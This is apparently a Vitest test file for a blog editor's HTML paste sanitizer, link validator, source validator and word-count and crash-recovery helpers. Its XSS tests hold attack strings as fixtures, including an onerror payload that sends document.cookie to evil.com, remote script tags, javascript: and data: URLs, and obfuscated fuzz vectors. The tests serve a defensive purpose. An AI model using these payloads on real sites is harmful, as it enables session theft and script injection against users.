import { describe, it, expect, beforeEach } from "vitest";
import { sanitizePastedHtml, isSafeUrl, htmlToPlainText } from "@/lib/editor/paste-sanitizer";
import { validateAndSanitizeSourceHtml } from "@/lib/editor/html-source-validator";
import { calculateEditorStats, crashRecovery } from "@/lib/editor/editor-stats";

describe("Step 145: Paste Sanitizer & XSS Defense", () => {
  it("allows safe semantic tags and attributes", () => {
    const input = `<p>Hello <strong>bold</strong>, <em>italic</em>, <a href="https://example.com" target="_blank">link</a></p>`;
    const output = sanitizePastedHtml(input);
    expect(output).toContain("<p>");
    expect(output).toContain("<strong>bold</strong>");
    expect(output).toContain("<em>italic</em>");
    expect(output).toContain('href="https://example.com"');
    expect(output).toContain('target="_blank"');
    expect(output).toContain('rel="noopener noreferrer"');
  });

  it("strips script tags and inner script content completely", () => {
    const input = `<p>Safe text</p><script>alert('pwned')</script><script src="https://evil.com/xss.js"></script>`;
    const output = sanitizePastedHtml(input);
    expect(output).not.toContain("<script");
    expect(output).not.toContain("alert('pwned')");
    expect(output).not.toContain("evil.com");
    expect(output).toContain("<p>Safe text</p>");
  });

  it("strips iframes, objects, forms, and embeds", () => {
    const input = `<div>Safe</div><iframe src="https://evil.com"></iframe><form action="/steal"><input type="text"/></form><object data="evil.swf"></object>`;
    const output = sanitizePastedHtml(input);
    expect(output).not.toContain("<iframe");
    expect(output).not.toContain("<form");
    expect(output).not.toContain("<object");
    expect(output).not.toContain("<input");
  });

  it("strips inline event handlers (onclick, onerror, onload, onmouseover)", () => {
    const input = `<p onclick="alert(1)">Click</p><img src="https://example.com/pic.jpg" alt="test" onerror="fetch('https://evil.com/'+document.cookie)" />`;
    const output = sanitizePastedHtml(input);
    expect(output).not.toContain("onclick");
    expect(output).not.toContain("onerror");
    expect(output).not.toContain("alert(1)");
    expect(output).not.toContain("document.cookie");
    expect(output).toContain("<p>Click</p>");
    expect(output).toContain('<img src="https://example.com/pic.jpg" alt="test">');
  });

  it("strips inline style tags and style attributes to prevent CSS exfiltration", () => {
    const input = `<style>body { background: red; }</style><p style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:black;">Overlay</p>`;
    const output = sanitizePastedHtml(input);
    expect(output).not.toContain("<style");
    expect(output).not.toContain("style=");
    expect(output).toContain("<p>Overlay</p>");
  });

  it("strictly rejects javascript: and data: protocols in hrefs", () => {
    const attacks = [
      `<a href="javascript:alert(1)">Click here</a>`,
      `<a href="   JaVaScRiPt:alert(document.cookie)  ">Click here</a>`,
      `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Click</a>`,
      `<a href="vbscript:msgbox(1)">Click</a>`,
    ];

    for (const attack of attacks) {
      const output = sanitizePastedHtml(attack);
      expect(output).not.toContain("href=");
      expect(output).toContain("Click");
    }
  });

  it("supports rel='nofollow' attribute if specified on links", () => {
    const input = `<a href="https://external.com" rel="nofollow">External Sponsor</a>`;
    const output = sanitizePastedHtml(input);
    expect(output).toContain('rel="nofollow"');
  });

  it("supports paste-as-plain-text mode, stripping all tags into clean paragraphs", () => {
    const input = `<div><h1>Article Title</h1><p>First paragraph with <a href="#">link</a> and <b>bold</b>.</p><h2>Subheading</h2><p>Second paragraph.</p></div>`;
    const output = sanitizePastedHtml(input, { pasteAsPlainText: true });
    expect(output).not.toContain("<h1>");
    expect(output).not.toContain("<h2>");
    expect(output).not.toContain("<a");
    expect(output).not.toContain("<b>");
    expect(output).toContain("<p>Article Title</p>");
    expect(output).toContain("<p>First paragraph with link and bold.</p>");
    expect(output).toContain("<p>Subheading</p>");
    expect(output).toContain("<p>Second paragraph.</p>");
  });

  it("fuzz test: handles deeply nested, malformed, and obfuscated attack vectors", () => {
    const vectors = [
      `<<SCRIPT>alert("XSS");//<</SCRIPT>`,
      `<IMG SRC="jav&#x09;ascript:alert('XSS');">`,
      `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>`,
      `<img src="x" onerror="&#x61;&#x6c;&#x65;&#x72;&#x74;(1)">`,
      `<SCRIPT/XSS SRC="http://evil.com/xss.js"></SCRIPT>`,
      `<!--<script>alert(1)</script>-->Safe comment test`,
    ];

    for (const vector of vectors) {
      const output = sanitizePastedHtml(vector);
      expect(output).not.toContain("<script");
      expect(output).not.toContain("onerror");
      expect(output).not.toContain("javascript:");
    }
  });
});

describe("Step 146: Link Security & Validation", () => {
  it("validates safe web protocols and relative URLs", () => {
    expect(isSafeUrl("https://que.qubickle.com")).toBe(true);
    expect(isSafeUrl("http://localhost:3000")).toBe(true);
    expect(isSafeUrl("mailto:team@que.qubickle.com")).toBe(true);
    expect(isSafeUrl("/u/acme/blog/my-post")).toBe(true);
    expect(isSafeUrl("#section-heading")).toBe(true);
  });

  it("rejects malicious, dangerous, and unsupported protocols", () => {
    expect(isSafeUrl("javascript:alert(1)")).toBe(false);
    expect(isSafeUrl("  javascript:void(0)  ")).toBe(false);
    expect(isSafeUrl("JAVASCRIPT:prompt(1)")).toBe(false);
    expect(isSafeUrl("data:text/html,<script>alert(1)</script>")).toBe(false);
    expect(isSafeUrl("vbscript:MsgBox(1)")).toBe(false);
    expect(isSafeUrl("")).toBe(false);
    expect(isSafeUrl(null)).toBe(false);
    expect(isSafeUrl(undefined)).toBe(false);
  });
});

describe("Step 148: HTML Source Validator & Round-Trip Sanitizer", () => {
  it("accepts valid, well-formed HTML without errors", () => {
    const raw = `<h2>Section 1</h2><p>This is a <strong>valid</strong> paragraph with a <a href="https://example.com">link</a>.</p><blockquote>A quote</blockquote><hr>`;
    const res = validateAndSanitizeSourceHtml(raw);
    expect(res.valid).toBe(true);
    expect(res.errors).toHaveLength(0);
    expect(res.sanitizedHtml).toContain("<h2>Section 1</h2>");
    expect(res.sanitizedHtml).toContain("<strong>valid</strong>");
    expect(res.sanitizedHtml).toContain("<hr>");
  });

  it("rejects forbidden tags with descriptive, actionable error reasons", () => {
    const withScript = `<p>Test</p><script>console.log(1)</script>`;
    const res1 = validateAndSanitizeSourceHtml(withScript);
    expect(res1.valid).toBe(false);
    expect(res1.errors.some((e) => e.includes("<script>"))).toBe(true);

    const withIframe = `<p>Test</p><iframe src="https://evil.com"></iframe>`;
    const res2 = validateAndSanitizeSourceHtml(withIframe);
    expect(res2.valid).toBe(false);
    expect(res2.errors.some((e) => e.includes("<iframe>"))).toBe(true);

    const withStyle = `<style>.text { color: red; }</style><p>Test</p>`;
    const res3 = validateAndSanitizeSourceHtml(withStyle);
    expect(res3.valid).toBe(false);
    expect(res3.errors.some((e) => e.includes("<style>"))).toBe(true);

    const withForm = `<form action="/submit"><input type="text"/></form>`;
    const res4 = validateAndSanitizeSourceHtml(withForm);
    expect(res4.valid).toBe(false);
    expect(res4.errors.some((e) => e.includes("<form>"))).toBe(true);
  });

  it("rejects mismatched and unclosed tags with specific reasons", () => {
    const mismatched = `<div><p>Paragraph</div></p>`;
    const res1 = validateAndSanitizeSourceHtml(mismatched);
    expect(res1.valid).toBe(false);
    expect(res1.errors.some((e) => e.includes("Mismatched closing tag"))).toBe(true);

    const unclosed = `<h2>Heading</h2><p>Unclosed paragraph`;
    const res2 = validateAndSanitizeSourceHtml(unclosed);
    expect(res2.valid).toBe(false);
    expect(res2.errors.some((e) => e.includes("Unclosed HTML tags"))).toBe(true);
  });

  it("rejects inline event handlers in source view", () => {
    const raw = `<p onclick="doSomething()">Click me</p>`;
    const res = validateAndSanitizeSourceHtml(raw);
    expect(res.valid).toBe(false);
    expect(res.errors.some((e) => e.includes("Inline event handlers"))).toBe(true);
  });

  it("rejects javascript: schemes in links with reason", () => {
    const raw = `<p><a href="javascript:alert(1)">Click</a></p>`;
    const res = validateAndSanitizeSourceHtml(raw);
    expect(res.valid).toBe(false);
    expect(res.errors.some((e) => e.includes("JavaScript"))).toBe(true);
  });
});

describe("Step 149: Word Count, Reading Time & Crash Recovery", () => {
  it("calculates accurate word count, character count, and reading time", () => {
    const sample = `<p>This is a test post that contains exactly ten words here.</p>`;
    const stats = calculateEditorStats(sample);
    expect(stats.words).toBe(11);
    expect(stats.characters).toBe(57);
    expect(stats.readingTimeMinutes).toBe(1);
    expect(stats.readingTimeString).toBe("1 min read");
  });

  it("calculates multi-minute reading time accurately based on 200 wpm standard", () => {
    // Generate 450 words
    const words = Array.from({ length: 450 }, (_, i) => `word${i}`).join(" ");
    const html = `<p>${words}</p>`;
    const stats = calculateEditorStats(html);
    expect(stats.words).toBe(450);
    // 450 / 200 = 2.25 -> ceil = 3 min read
    expect(stats.readingTimeMinutes).toBe(3);
    expect(stats.readingTimeString).toBe("3 min read");
  });

  it("handles empty and malformed content safely", () => {
    const emptyStats = calculateEditorStats("");
    expect(emptyStats.words).toBe(0);
    expect(emptyStats.characters).toBe(0);
    expect(emptyStats.readingTimeMinutes).toBe(1);
  });

  describe("Crash Recovery Manager", () => {
    const mockPostId = "b9213456-789a-bcde-f012-3456789abcde";

    beforeEach(() => {
      // Mock localStorage for test environment
      const store: Record<string, string> = {};
      globalThis.localStorage = {
        getItem: (key: string) => store[key] ?? null,
        setItem: (key: string, value: string) => {
          store[key] = value;
        },
        removeItem: (key: string) => {
          delete store[key];
        },
        clear: () => {
          for (const k in store) delete store[k];
        },
        length: 0,
        key: () => null,
      } as any;
    });

    it("saves and loads local recovery snapshot", () => {
      crashRecovery.save(mockPostId, "My Draft Post", "<p>Draft content in progress</p>");
      const snapshot = crashRecovery.load(mockPostId);
      expect(snapshot).not.toBeNull();
      expect(snapshot?.postId).toBe(mockPostId);
      expect(snapshot?.title).toBe("My Draft Post");
      expect(snapshot?.html).toBe("<p>Draft content in progress</p>");
      expect(snapshot?.timestamp).toBeGreaterThan(0);
    });

    it("clears recovery snapshot on demand", () => {
      crashRecovery.save(mockPostId, "To Be Cleared", "<p>Content</p>");
      expect(crashRecovery.load(mockPostId)).not.toBeNull();
      crashRecovery.clear(mockPostId);
      expect(crashRecovery.load(mockPostId)).toBeNull();
    });

    it("returns null for non-existent post recovery", () => {
      const snapshot = crashRecovery.load("non-existent-post-id");
      expect(snapshot).toBeNull();
    });
  });
});
